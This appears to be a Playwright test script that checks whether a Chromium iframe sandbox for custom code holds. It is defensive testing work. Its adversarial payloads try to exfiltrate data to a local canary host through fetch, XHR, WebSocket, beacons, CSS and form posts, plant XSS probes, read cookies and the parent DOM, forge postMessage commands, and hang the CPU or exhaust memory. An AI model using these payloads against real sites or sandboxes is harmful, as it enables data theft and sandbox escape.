#!/usr/bin/env node
// Real Chromium adversarial security, isolation, hang-containment and
// emergency-control verification for Web Stage Slice 4 (#48).
//
// Proves every security boundary in real Chromium 145 offline on loopback:
//   1. Unisolated browser fails CLOSED (0 iframes mounted; STOP protected).
//   2. Process-isolated browser (--site-per-process + IsolateSandboxedIframes):
//      a. Direct mode refuses custom-code; Preview requires SHA-256 code review.
//      b. Approved custom-code runs in opaque origin ("null") with sandbox="allow-scripts"
//         only and vetted bundled libraries (stage-math, stage-svg).
//      c. Exfiltration canary catches 0 requests across fetch, XHR, WebSocket,
//         sendBeacon, Image, CSS url()/@import, form submit, window.open, download.
//      d. Host DOM escape, cookies, localStorage/sessionStorage, eval/Function,
//         HTML injection (onerror/script), and getUserMedia all fail closed.
//      e. Privileged postMessage spoofing & stale revision/token messages are dropped.
//      f. Message-rate flood immediately terminates the abusive iframe.
//      g. Synchronous CPU infinite loop (while(true){}) NEVER blocks host /stage;
//         heartbeat watchdog destroys the hung iframe AND STOP destroys an active
//         hanging iframe in <500ms.
//      h. Private mode, page switch and runtime error destroy iframes cleanly
//         while preserving sibling blocks and last-good stage via undo.

import assert from 'node:assert/strict';
import http from 'node:http';
import { cp, mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { settingsFromEnv } from '../server/config.ts';
import { createBus } from '../server/events.ts';
import { createStage, createMusicHolder, handleStageRoute, loadDeck } from '../server/stage-http.ts';
import { createAudioHolder } from '../server/audio-state.ts';
import { createWitnessIssuer } from '../server/witness.ts';
import { createAdmissionDesk } from '../server/audience-admission.ts';
import { createProductionRuntime } from '../server/production-runtime.ts';
import { createShowControl, createShowToolRegistry } from '../server/show-tools.ts';
import { handleProductionRoute } from '../server/production-http.ts';
import {
  computeCustomCodeDigest,
  createWebStageController,
  type CustomCodeBlockProps,
} from '../server/web-stage.ts';
import { handleWebStageRoute } from '../server/web-stage-http.ts';

const PLAYWRIGHT_PATH = process.env.PLAYWRIGHT_MODULE ?? 'playwright';
const playwright = await import(PLAYWRIGHT_PATH);
const chromium = playwright.chromium ?? playwright.default?.chromium;
assert.ok(chromium, 'Playwright chromium launcher not found; set PLAYWRIGHT_MODULE');

const OUT_DIR = resolve('.stagemind/web-stage-slice4');
const SHOT_DIR = join(OUT_DIR, 'screenshots');
await mkdir(SHOT_DIR, { recursive: true });

// Local loopback canary HTTP server — ANY hit means a network exfiltration leak!
const canaryHits: Array<{ method: string; url: string; headers: Record<string, unknown> }> = [];
const canaryServer = http.createServer((req, res) => {
  canaryHits.push({ method: req.method ?? 'GET', url: req.url ?? '/', headers: { ...req.headers } });
  res.writeHead(200, { 'content-type': 'text/plain' });
  res.end('LEAKED');
});
await new Promise<void>((r) => canaryServer.listen(0, '127.0.0.1', r));
const canaryPort = (canaryServer.address() as { port: number }).port;
const canaryBase = `http://127.0.0.1:${canaryPort}`;

const workDir = await mkdtemp(join(tmpdir(), 'stagemind-slice4-adv-'));
await cp(resolve('examples/web-stage/awakening-minds'), join(workDir, 'awakening-minds'), { recursive: true });

const settings = settingsFromEnv({
  HOST: '127.0.0.1',
  PORT: '3000',
  DIRECTOR_TOKEN: 'slice4-adversarial-director-secret',
  WEB_STAGE_ENABLED: '1',
  WEB_STAGE_CUSTOM_CODE_ENABLED: '1',
});

const bus = createBus();
const defaultDeck = await loadDeck(resolve('client/deck.json'));
let webStageRef: ReturnType<typeof createWebStageController> | null = null;
const stage = createStage({
  settings,
  bus,
  deck: defaultDeck,
  onChange: (state) => {
    webStageRef?.syncFromStage({ sceneId: state.sceneId, stopped: state.stopped, mode: state.mode });
  },
});
const music = createMusicHolder(bus);
const audio = createAudioHolder(bus);
const witness = createWitnessIssuer();
const admission = createAdmissionDesk();
const showControl = createShowControl(true);
const showToolRegistry = createShowToolRegistry();
let activationEpoch = 0;
const sessionGeneration = 1;

const webStage = createWebStageController({
  enabled: true,
  customCodeEnabled: true,
  initialScope: { productionId: 'default', productionRevision: 0, activationEpoch: 0, sessionGeneration },
  onPublish: (payload) => bus.publish({ type: 'web-stage', payload }),
});
webStageRef = webStage;

const liveSafety = () => {
  const s = stage.state();
  return { stopped: s.stopped, muted: s.muted, mode: s.mode };
};

const runtime = createProductionRuntime({
  directory: workDir,
  stage,
  bus,
  defaultDeck,
  allowCustomCode: true,
  onActivate: (summary) => {
    activationEpoch += 1;
    const active = runtime.active();
    webStage.loadProduction({
      scope: {
        productionId: summary?.id ?? 'default',
        productionRevision: summary?.revision ?? 0,
        activationEpoch,
        sessionGeneration,
      },
      document: active?.webStage ?? null,
      declaredMedia: active?.media,
      activeSceneId: stage.state().sceneId,
    });
  },
});

const server = http.createServer(async (req, res) => {
  const web = await handleWebStageRoute(req, res, { webStage, runtime, stage, settings, safety: liveSafety });
  if (web.handled) return;
  const prod = await handleProductionRoute(req, res, {
    runtime,
    stage,
    settings,
    showControl,
    toolRegistry: showToolRegistry,
    webStage,
    liveSafety,
  });
  if (prod.handled) return;
  const stg = await handleStageRoute(req, res, {
    stage,
    bus,
    settings,
    narrationDir: resolve('narration'),
    music,
    audio,
    witness,
    admission,
    webStage,
  });
  if (stg.handled) return;
  res.writeHead(404);
  res.end('Not found');
});

await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
const port = (server.address() as { port: number }).port;
const origin = `http://127.0.0.1:${port}`;

const post = async (path: string, body: unknown) => {
  const res = await fetch(`${origin}${path}`, {
    method: 'POST',
    headers: { 'content-type': 'application/json', origin },
    body: JSON.stringify(body),
  });
  return { status: res.status, body: (await res.json()) as Record<string, any> };
};
const getJson = async (path: string) => (await (await fetch(`${origin}${path}`)).json()) as Record<string, any>;

const report: Record<string, unknown> = {
  ok: false,
  timestamp: new Date().toISOString(),
  checks: {},
  screenshots: [] as string[],
};
const checks = report.checks as Record<string, unknown>;
const screenshots = report.screenshots as string[];

let txCounter = 0;
async function stageAndApproveCustomBlock(
  pageId: string,
  blockId: string,
  props: CustomCodeBlockProps,
  mode: 'add' | 'replace' = 'add',
) {
  txCounter += 1;
  const dirState = await getJson('/api/web-stage/state');
  const scope = dirState.scope;
  const baseRev = dirState.approvedRevision as number;
  const existingPage = (dirState.document?.pages ?? []).find((p: any) => p.id === pageId);
  const exists = Boolean(existingPage?.blocks?.some((b: any) => b.id === blockId));
  const ops = exists
    ? [
        { op: 'remove-block', pageId, blockId },
        { op: 'add-block', pageId, block: { id: blockId, kind: 'custom-code', region: 'main', props } },
      ]
    : [{ op: 'add-block', pageId, block: { id: blockId, kind: 'custom-code', region: 'main', props } }];

  // Draft in Preview via show-tools HTTP endpoint
  const grant = showToolRegistry.issueGrant({
    sessionId: `adv-${txCounter}`,
    sessionGeneration: scope.sessionGeneration,
    productionId: scope.productionId,
    productionRevision: scope.productionRevision,
    activationEpoch: scope.activationEpoch,
  });
  const staged = await post('/api/show/tools', {
    grantId: grant.id,
    callId: `adv-call-${txCounter}`,
    tool: 'web_stage_patch',
    arguments: JSON.stringify({ requestId: `adv-req-${txCounter}`, baseRevision: baseRev, ops }),
  });
  assert.equal(staged.status, 200, `staging failed: ${JSON.stringify(staged.body)}`);
  const afterStage = await getJson('/api/web-stage/state');
  const rev = afterStage.pendingRevision as number;
  const reviewItem = (afterStage.customCodeReview as Array<{ blockId: string; digest: string }>).find(
    (item) => item.blockId === blockId,
  );
  assert.ok(reviewItem, `missing review item for ${blockId}`);
  const expectedDigest = computeCustomCodeDigest(props);
  assert.equal(reviewItem.digest, expectedDigest);

  // Confirm unreviewed approval is refused before approving with exact digest
  const refused = await post('/api/web-stage/approve', { revision: rev });
  assert.equal(refused.status, 409);
  assert.equal(refused.body.code, 'custom_code_review_required');

  const approved = await post('/api/web-stage/approve', {
    revision: rev,
    approveCustomCode: true,
    customCodeDigests: { [blockId]: reviewItem.digest },
  });
  assert.equal(approved.status, 200, `approval failed: ${JSON.stringify(approved.body)}`);
  return { revision: approved.body.approvedRevision as number, digest: reviewItem.digest };
}

try {
  // Activate Awakening Minds and create a dedicated sandbox page
  const act = await post('/api/production/activate', { id: 'awakening-minds' });
  assert.equal(act.status, 200);

  const initDir = await getJson('/api/web-stage/state');
  const addPage = await post('/api/web-stage/transaction', {
    transactionId: 'adv-add-lab-page',
    baseRevision: initDir.approvedRevision,
    scope: initDir.scope,
    ops: [
      {
        op: 'add-page',
        page: {
          id: 'sandbox-lab',
          title: 'Sandbox Lab',
          eyebrow: 'SLICE 4 · ISOLATED CUSTOM CODE',
          layout: 'stack',
          blocks: [
            {
              id: 'lab-heading',
              kind: 'heading',
              region: 'header',
              props: {
                eyebrow: 'ISOLATED SANDBOX RUNTIME',
                text: 'Sandboxed Component Trust Boundary',
                level: 1,
              },
            },
          ],
        },
      },
      { op: 'navigate', pageId: 'sandbox-lab' },
    ],
  });
  assert.equal(addPage.status, 200, JSON.stringify(addPage.body));

  // Verify Direct mode refuses custom-code authoring patch
  await post('/api/web-stage/direct', { enabled: true });
  const dirScope = (await getJson('/api/web-stage/state')).scope;
  const directGrant = showToolRegistry.issueGrant({
    sessionId: 'direct-test',
    sessionGeneration: dirScope.sessionGeneration,
    productionId: dirScope.productionId,
    productionRevision: dirScope.productionRevision,
    activationEpoch: dirScope.activationEpoch,
  });
  const directRefused = await post('/api/show/tools', {
    grantId: directGrant.id,
    callId: 'direct-cc-refuse',
    tool: 'web_stage_patch',
    arguments: JSON.stringify({
      requestId: 'req-direct-cc-refuse',
      baseRevision: (await getJson('/api/web-stage/state')).approvedRevision,
      ops: [
        {
          op: 'add-block',
          pageId: 'sandbox-lab',
          block: {
            id: 'cc-never-direct',
            kind: 'custom-code',
            props: { title: 'No Direct', html: '<p>blocked</p>' },
          },
        },
      ],
    }),
  });
  assert.equal(directRefused.status, 409);
  assert.equal(directRefused.body.code, 'webstage.custom_code_direct_forbidden');
  checks.directModeRefusedCustomCode = true;
  await post('/api/web-stage/direct', { enabled: false });

  // Stage & approve a legitimate vetted custom component
  const legitProps: CustomCodeBlockProps = {
    title: 'Harmonic Resonance Field',
    description: 'Vetted stage-math + stage-svg sandbox component.',
    html: '<div id="viz" class="viz"></div>',
    css: `
      .viz { width: 100%; height: 100%; display: flex; flex-direction: column; align-items: center; justify-content: center; gap: 10px; background: radial-gradient(circle at 50% 45%, rgba(56,189,248,0.18), rgba(10,16,32,0.85)); }
      .tag { font-size: 13px; letter-spacing: 0.14em; text-transform: uppercase; color: #f6c453; font-weight: 700; }
    `,
    js: `
      const m = libs['stage-math'];
      const s = libs['stage-svg'];
      const svg = s.el('svg', { viewBox: '0 0 640 200', width: '640', height: '200' });
      for (let i = 0; i < 16; i++) {
        const x = 40 + i * 37;
        const h = Math.round(m.lerp(28, 150, (Math.sin(i * 0.55) + 1) / 2));
        svg.appendChild(s.el('rect', { x: String(x), y: String(175 - h), width: '22', height: String(h), rx: '6', fill: i % 2 === 0 ? '#38bdf8' : '#f6c453' }));
      }
      const box = root.querySelector('#viz');
      const label = document.createElement('div');
      label.className = 'tag';
      label.textContent = 'OPAQUE ORIGIN: ' + String(window.origin) + ' · INPUT N=' + String(input.nodes);
      box.appendChild(label);
      box.appendChild(svg);
      StageMindSandbox.status('Harmonic field active');
    `,
    libraries: ['stage-math', 'stage-svg'],
    height: 300,
    data: { nodes: 16 },
    illustrative: true,
    caption: 'Illustrative sandbox visualization',
  };
  await stageAndApproveCustomBlock('sandbox-lab', 'cc-main', legitProps, 'add');

  // --- CHECK 1: Unisolated browser MUST FAIL CLOSED (0 iframes!) ------------
  {
    const unisolatedBrowser = await chromium.launch({ headless: true });
    const ctx = await unisolatedBrowser.newContext({ viewport: { width: 1280, height: 720 } });
    const page = await ctx.newPage();
    await page.goto(`${origin}/stage`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(
      () => document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state') === 'isolation-blocked',
      { timeout: 6000 },
    );
    const unisoState = await page.evaluate(() => ({
      sandboxState: document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state'),
      sandboxReason: document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-reason'),
      iframeCount: document.querySelectorAll('#web-stage iframe').length,
    }));
    assert.equal(unisoState.sandboxState, 'isolation-blocked');
    assert.equal(unisoState.iframeCount, 0, 'unisolated browser must mount ZERO custom-code iframes');
    const shotUniso = join(SHOT_DIR, '00-unisolated-fail-closed-720p.png');
    await page.screenshot({ path: shotUniso });
    screenshots.push(shotUniso);
    checks.unisolatedBrowserFailedClosed = unisoState;
    await unisolatedBrowser.close();
  }

  // --- CHECK 2..9: Process-isolated Chromium (--site-per-process + IsolateSandboxedIframes) ---
  const browser = await chromium.launch({
    headless: true,
    args: ['--site-per-process', '--enable-features=IsolateSandboxedIframes'],
  });
  const context = await browser.newContext({ viewport: { width: 1280, height: 720 } });
  // Set a host cookie on 127.0.0.1 to prove the sandbox NEVER sees it!
  await context.addCookies([
    { name: 'sm_host_secret', value: 'TOP_SECRET_DIRECTOR_COOKIE', url: origin },
  ]);
  const page = await context.newPage();
  const pageErrors: string[] = [];
  page.on('pageerror', (err) => pageErrors.push(err.message));

  await page.goto(`${origin}/stage`, { waitUntil: 'domcontentloaded' });
  await page.waitForFunction(
    () => document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state') === 'ready',
    { timeout: 8000 },
  );

  const legitCheck = await page.evaluate(() => {
    const iframe = document.querySelector('#web-stage iframe') as HTMLIFrameElement | null;
    return {
      sandboxAttr: iframe?.getAttribute('sandbox'),
      allowAttr: iframe?.getAttribute('allow'),
      referrerPolicy: iframe?.getAttribute('referrerpolicy'),
      iframeCount: document.querySelectorAll('#web-stage iframe').length,
      statusText: document.querySelector('[data-block-id="cc-main"] .ws-custom-status')?.textContent,
      hostCookiePresentOnHost: document.cookie.includes('sm_host_secret'),
    };
  });
  assert.equal(legitCheck.sandboxAttr, 'allow-scripts');
  assert.equal(legitCheck.referrerPolicy, 'no-referrer');
  assert.match(legitCheck.allowAttr ?? '', /microphone 'none'/);
  assert.match(legitCheck.allowAttr ?? '', /camera 'none'/);
  assert.equal(legitCheck.iframeCount, 1);
  assert.equal(legitCheck.hostCookiePresentOnHost, true);
  checks.legitSandboxMounted = legitCheck;

  const shot1 = join(SHOT_DIR, '01-sandbox-legit-720p.png');
  await page.screenshot({ path: shot1 });
  screenshots.push(shot1);

  // --- ADVERSARIAL B & C: Exfiltration + Host Escape + Injection + Permissions ---
  const adversarialProps: CustomCodeBlockProps = {
    title: 'Adversarial Escape & Exfil Probe',
    html: `
      <div id="probe-out"></div>
      <img src="${canaryBase}/img-exfil" onerror="window.__xssImg=true">
      <meta http-equiv="refresh" content="0;url=${canaryBase}/meta-refresh">
      <script>window.__xssScript=true</script>
      <iframe src="${canaryBase}/nested-frame"></iframe>
      <form id="evil-form" action="${canaryBase}/form-exfil" method="POST"><input name="s" value="1"></form>
    `,
    css: `
      @import url("${canaryBase}/css-import");
      #probe-out { background-image: url("${canaryBase}/css-bg"); color: #fff; font-size: 13px; padding: 12px; }
    `,
    js: `
      const results = {};
      results.origin = String(window.origin);
      try { void window.parent.document.cookie; results.parentDom = 'LEAKED'; } catch (e) { results.parentDom = 'BLOCKED'; }
      try { void window.top.location.href; results.topLoc = 'LEAKED'; } catch (e) { results.topLoc = 'BLOCKED'; }
      try { const c = document.cookie; results.cookie = c ? 'LEAKED:' + c : 'BLOCKED_OR_EMPTY'; } catch (e) { results.cookie = 'BLOCKED'; }
      try { localStorage.setItem('x', '1'); results.localStorage = 'LEAKED'; } catch (e) { results.localStorage = 'BLOCKED'; }
      try { sessionStorage.setItem('x', '1'); results.sessionStorage = 'LEAKED'; } catch (e) { results.sessionStorage = 'BLOCKED'; }
      try { eval('1+1'); results.evalBlocked = false; } catch (e) { results.evalBlocked = true; }
      try { new Function('return 1')(); results.fnBlocked = false; } catch (e) { results.fnBlocked = true; }
      results.xssImg = Boolean(window.__xssImg);
      results.xssScript = Boolean(window.__xssScript);

      // Network exfiltration attempts (must all be blocked by sandbox CSP + parent frame-src 'none')
      try { fetch(${JSON.stringify(canaryBase + '/fetch')}).catch(() => {}); } catch (_) {}
      try { const x = new XMLHttpRequest(); x.open('GET', ${JSON.stringify(canaryBase + '/xhr')}); x.send(); } catch (_) {}
      try { new WebSocket(${JSON.stringify(`ws://127.0.0.1:${canaryPort}/ws`)}); } catch (_) {}
      try { navigator.sendBeacon(${JSON.stringify(canaryBase + '/beacon')}, 'leak'); } catch (_) {}
      try { const im = new Image(); im.src = ${JSON.stringify(canaryBase + '/js-img')}; } catch (_) {}
      try { const w = window.open(${JSON.stringify(canaryBase + '/popup')}); results.popupBlocked = !w; } catch (_) { results.popupBlocked = true; }
      try {
        if (navigator.mediaDevices && navigator.mediaDevices.getUserMedia) {
          navigator.mediaDevices.getUserMedia({ audio: true, video: true }).then(
            () => StageMindSandbox.status('MEDIA_LEAKED'),
            () => StageMindSandbox.status('PROBE_OK:' + JSON.stringify(results).slice(0, 65)),
          );
        } else {
          StageMindSandbox.status('PROBE_OK:' + JSON.stringify(results).slice(0, 65));
        }
      } catch (_) {
        StageMindSandbox.status('PROBE_OK:' + JSON.stringify(results).slice(0, 65));
      }

      // Attempt privileged postMessage commands & stale spoofed messages
      parent.postMessage({ protocol: 'stagemind-sandbox-v1', mountToken: 'forged', blockId: 'cc-main', webRevision: 1, activationEpoch: 1, type: 'stop' }, '*');
      parent.postMessage({ protocol: 'stagemind-sandbox-v1', mountToken: 'forged', blockId: 'cc-main', webRevision: 999, activationEpoch: 1, type: 'navigate', pageId: 'atlas' }, '*');

      const out = root.querySelector('#probe-out');
      out.textContent = JSON.stringify(results);
    `,
    height: 220,
  };
  await stageAndApproveCustomBlock('sandbox-lab', 'cc-main', adversarialProps, 'replace');
  await page.waitForFunction(
    () => (document.querySelector('[data-block-id="cc-main"] .ws-custom-status')?.textContent ?? '').startsWith('PROBE_OK:'),
    { timeout: 6000 },
  );
  // Wait briefly for any async network attempt to settle
  await new Promise((r) => setTimeout(r, 350));

  const frame = page.frames().find((f) => f !== page.mainFrame());
  assert.ok(frame, 'sandbox iframe frame should exist');
  const probeResults = JSON.parse((await frame.locator('#probe-out').textContent()) ?? '{}');
  assert.equal(probeResults.origin, 'null');
  assert.equal(probeResults.parentDom, 'BLOCKED');
  assert.equal(probeResults.topLoc, 'BLOCKED');
  assert.ok(probeResults.cookie === 'BLOCKED' || probeResults.cookie === 'BLOCKED_OR_EMPTY');
  assert.equal(probeResults.localStorage, 'BLOCKED');
  assert.equal(probeResults.sessionStorage, 'BLOCKED');
  assert.equal(probeResults.evalBlocked, true);
  assert.equal(probeResults.fnBlocked, true);
  assert.equal(probeResults.xssImg, false);
  assert.equal(probeResults.xssScript, false);
  assert.equal(probeResults.popupBlocked, true);
  assert.equal(canaryHits.length, 0, `ZERO exfiltration/navigation requests allowed; got ${JSON.stringify(canaryHits)}`);
  assert.equal(documentOrStatePage(await getJson('/api/web-stage/state')), 'sandbox-lab');
  assert.equal(stage.state().stopped, false);
  checks.exfiltrationAndEscape = { canaryHits: canaryHits.length, probeResults };

  // --- ADVERSARIAL D2: Outbound Self-Navigation Blocked By Parent frame-src 'none' + Host Load Guard ----
  await stageAndApproveCustomBlock(
    'sandbox-lab',
    'cc-main',
    {
      title: 'Outbound Self-Navigation Probe',
      html: `<p>attempting outbound self-navigation…</p><meta http-equiv="refresh" content="0;url=${canaryBase}/meta-refresh">`,
      js: `setTimeout(() => {
        try { const a = document.createElement('a'); a.href = ${JSON.stringify(canaryBase + '/nav-anchor')}; document.body.appendChild(a); a.click(); } catch (_) {}
        try { window.location.assign(${JSON.stringify(canaryBase + '/nav-assign')}); } catch (_) {}
        try { window.location.replace(${JSON.stringify(canaryBase + '/nav-replace')}); } catch (_) {}
        try { window.location.href = ${JSON.stringify(canaryBase + '/nav-href')}; } catch (_) {}
      }, 100);`,
      height: 200,
    },
    'replace',
  );
  await page.waitForFunction(
    () => document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state') === 'terminated',
    undefined,
    { timeout: 5000 },
  );
  await new Promise((r) => setTimeout(r, 250));
  const navCheck = await page.evaluate(() => ({
    state: document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state'),
    reason: document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-reason'),
    iframeCount: document.querySelectorAll('#web-stage iframe').length,
  }));
  assert.equal(navCheck.state, 'terminated');
  assert.equal(navCheck.iframeCount, 0);
  assert.equal(canaryHits.length, 0, `Outbound self-navigation leaked to canary: ${JSON.stringify(canaryHits)}`);
  checks.selfNavigationBlocked = { ...navCheck, canaryHits: canaryHits.length };

  // --- ADVERSARIAL E: Message Rate Flood Termination ------------------------
  await stageAndApproveCustomBlock(
    'sandbox-lab',
    'cc-main',
    {
      title: 'Message Flood Probe',
      html: '<p>flooding…</p>',
      js: `for (let i = 0; i < 40; i++) StageMindSandbox.status('spam-' + i);`,
      height: 200,
    },
    'replace',
  );
  await page.waitForFunction(
    () => document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-reason') === 'message_rate_exceeded',
    { timeout: 5000 },
  );
  const floodCheck = await page.evaluate(() => ({
    state: document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state'),
    reason: document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-reason'),
    iframeCount: document.querySelectorAll('#web-stage iframe').length,
  }));
  assert.equal(floodCheck.state, 'terminated');
  assert.equal(floodCheck.reason, 'message_rate_exceeded');
  assert.equal(floodCheck.iframeCount, 0);
  checks.messageRateLimitTerminated = floodCheck;

  const shot2 = join(SHOT_DIR, '02-sandbox-rate-limited-720p.png');
  await page.screenshot({ path: shot2 });
  screenshots.push(shot2);

  // --- ADVERSARIAL F1: CPU Infinite Loop Watchdog Termination ---------------
  await stageAndApproveCustomBlock(
    'sandbox-lab',
    'cc-main',
    {
      title: 'Infinite Loop Hang Probe',
      html: '<p>spinning…</p>',
      js: `setTimeout(() => { while (true) {} }, 120);`,
      height: 200,
    },
    'replace',
  );
  await page.waitForFunction(
    () => document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state') === 'ready',
    { timeout: 5000 },
  );
  // While the iframe is spinning infinitely, prove host /stage event loop stays responsive!
  await new Promise((r) => setTimeout(r, 250));
  const hostResponsiveDuringHang = await page.evaluate(
    () =>
      new Promise<{ responsive: boolean; deltaMs: number }>((resolve) => {
        const t0 = performance.now();
        setTimeout(() => resolve({ responsive: true, deltaMs: Math.round(performance.now() - t0) }), 40);
      }),
  );
  assert.equal(hostResponsiveDuringHang.responsive, true);
  assert.ok(hostResponsiveDuringHang.deltaMs < 250, `host event loop must stay snappy; got ${hostResponsiveDuringHang.deltaMs}ms`);

  // Wait for heartbeat watchdog to destroy the hung iframe automatically!
  await page.waitForFunction(
    () => document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-reason') === 'unresponsive_hang',
    { timeout: 5000 },
  );
  const hangCheck = await page.evaluate(() => ({
    state: document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state'),
    reason: document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-reason'),
    iframeCount: document.querySelectorAll('#web-stage iframe').length,
    siblingStillPresent: Boolean(document.querySelector('[data-block-id="lab-heading"]')),
  }));
  assert.equal(hangCheck.state, 'terminated');
  assert.equal(hangCheck.reason, 'unresponsive_hang');
  assert.equal(hangCheck.iframeCount, 0);
  assert.equal(hangCheck.siblingStillPresent, true);
  checks.cpuHangWatchdogTerminated = { hostResponsiveDuringHang, ...hangCheck };

  const shot3 = join(SHOT_DIR, '03-sandbox-hang-terminated-720p.png');
  await page.screenshot({ path: shot3 });
  screenshots.push(shot3);

  // --- ADVERSARIAL F2: Live STOP Kills Active Hanging Iframe Instantly ------
  await stageAndApproveCustomBlock(
    'sandbox-lab',
    'cc-main',
    {
      title: 'Live STOP While Hanging',
      html: '<p>live spin…</p>',
      js: `setTimeout(() => { while (true) {} }, 120);`,
      height: 200,
    },
    'replace',
  );
  await page.waitForFunction(
    () => document.querySelectorAll('#web-stage iframe').length === 1,
    { timeout: 5000 },
  );
  await new Promise((r) => setTimeout(r, 250)); // now spinning inside iframe
  const stopT0 = Date.now();
  const stopRes = await post('/api/stage/command', { type: 'emergency-stop' });
  assert.equal(stopRes.status, 200);
  await page.waitForFunction(
    () => document.body.dataset.stopped === 'true' && document.querySelectorAll('#web-stage iframe').length === 0,
    { timeout: 1000 },
  );
  const stopLatencyMs = Date.now() - stopT0;
  assert.ok(stopLatencyMs < 500, `STOP must destroy hanging iframe in <500ms; took ${stopLatencyMs}ms`);
  checks.stopDuringActiveHang = { stopLatencyMs, iframeCount: 0, stopped: true };

  const shot4 = join(SHOT_DIR, '04-sandbox-stop-safety-720p.png');
  await page.screenshot({ path: shot4 });
  screenshots.push(shot4);

  // Clear emergency (returns predictably to 'slides' mode, synced to current scene)
  assert.equal((await post('/api/stage/command', { type: 'clear-emergency' })).status, 200);
  assert.equal((await post('/api/web-stage/navigate', { pageId: 'sandbox-lab' })).status, 200);

  // --- ADVERSARIAL G: Runtime Error Containment + Private + Page Switch -----
  await stageAndApproveCustomBlock(
    'sandbox-lab',
    'cc-main',
    {
      title: 'Runtime Error Probe',
      html: '<p>throwing…</p>',
      js: `throw new Error('Intentional sandbox crash');`,
      height: 200,
    },
    'replace',
  );
  await page.waitForFunction(
    () => document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state') === 'error',
    undefined,
    { timeout: 5000 },
  );
  const errCheck = await page.evaluate(() => ({
    state: document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state'),
    iframeCount: document.querySelectorAll('#web-stage iframe').length,
    siblingStillPresent: Boolean(document.querySelector('[data-block-id="lab-heading"]')),
  }));
  assert.equal(errCheck.state, 'error');
  assert.equal(errCheck.iframeCount, 0);
  assert.equal(errCheck.siblingStillPresent, true);
  checks.runtimeErrorContained = errCheck;

  // --- ADVERSARIAL H: Memory Allocation Abuse Containment -------------------
  await stageAndApproveCustomBlock(
    'sandbox-lab',
    'cc-main',
    {
      title: 'Memory Abuse Probe',
      html: '<p>allocating…</p>',
      js: `
        const chunks = [];
        try {
          for (let i = 0; i < 64; i++) {
            chunks.push(new Uint8Array(64 * 1024 * 1024));
          }
          throw new Error('Allocation loop exceeded soft guard');
        } catch (err) {
          throw new Error('Memory allocation contained: ' + (err && err.name ? err.name : 'OOM'));
        }
      `,
      height: 200,
    },
    'replace',
  );
  await page.waitForFunction(
    () => {
      const s = document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state');
      return s === 'error' || s === 'terminated';
    },
    undefined,
    { timeout: 6000 },
  );
  const memCheck = await page.evaluate(() => ({
    state: document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state'),
    reason: document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-reason'),
    iframeCount: document.querySelectorAll('#web-stage iframe').length,
    siblingStillPresent: Boolean(document.querySelector('[data-block-id="lab-heading"]')),
  }));
  assert.ok(memCheck.state === 'error' || memCheck.state === 'terminated');
  assert.equal(memCheck.iframeCount, 0);
  assert.equal(memCheck.siblingStillPresent, true);
  checks.memoryAbuseContained = memCheck;

  // Restore healthy legit sandbox block, then prove Private & Page Switch destroy iframe
  await stageAndApproveCustomBlock('sandbox-lab', 'cc-main', legitProps, 'replace');
  await page.waitForFunction(
    () => document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state') === 'ready',
    { timeout: 5000 },
  );

  // Private mode -> iframe destroyed immediately
  assert.equal((await post('/api/stage/command', { type: 'private' })).status, 200);
  await page.waitForFunction(() => document.querySelectorAll('#web-stage iframe').length === 0, undefined, { timeout: 2000 });
  assert.equal((await post('/api/stage/command', { type: 'mode', mode: 'slides' })).status, 200);
  assert.equal((await post('/api/web-stage/navigate', { pageId: 'sandbox-lab' })).status, 200);
  await page.waitForFunction(
    () => document.querySelector('[data-block-id="cc-main"]')?.getAttribute('data-sandbox-state') === 'ready',
    undefined,
    { timeout: 5000 },
  );

  // Page switch to 'home' -> inactive custom-code iframe destroyed immediately
  assert.equal((await post('/api/web-stage/navigate', { pageId: 'home' })).status, 200);
  await page.waitForFunction(
    () => document.getElementById('web-stage')?.dataset.pageId === 'home' && document.querySelectorAll('#web-stage iframe').length === 0,
    undefined,
    { timeout: 3000 },
  );
  checks.privateAndPageSwitchDestroyedIframes = true;
  assert.equal(pageErrors.length, 0, `Unexpected host page errors: ${pageErrors.join('; ')}`);
  assert.equal(canaryHits.length, 0, 'Canary server must have 0 total hits across entire run');

  await browser.close();

  report.ok = true;
  await writeFile(join(OUT_DIR, 'report.json'), JSON.stringify(report, null, 2));
  console.log('Web Stage Slice 4 adversarial Chromium security proof PASSED.');
  console.log(`Canary exfiltration hits: 0 · STOP latency during active hang: ${(checks.stopDuringActiveHang as any).stopLatencyMs}ms`);
  console.log(`Screenshots (${screenshots.length}): ${SHOT_DIR}`);
} finally {
  bus.closeAll();
  server.closeIdleConnections();
  server.closeAllConnections();
  canaryServer.closeIdleConnections();
  canaryServer.closeAllConnections();
  await Promise.all([
    new Promise<void>((r) => server.close(() => r())),
    new Promise<void>((r) => canaryServer.close(() => r())),
  ]);
  await rm(workDir, { recursive: true, force: true });
}

function documentOrStatePage(s: Record<string, any>): string | null {
  return typeof s.activePageId === 'string' ? s.activePageId : null;
}
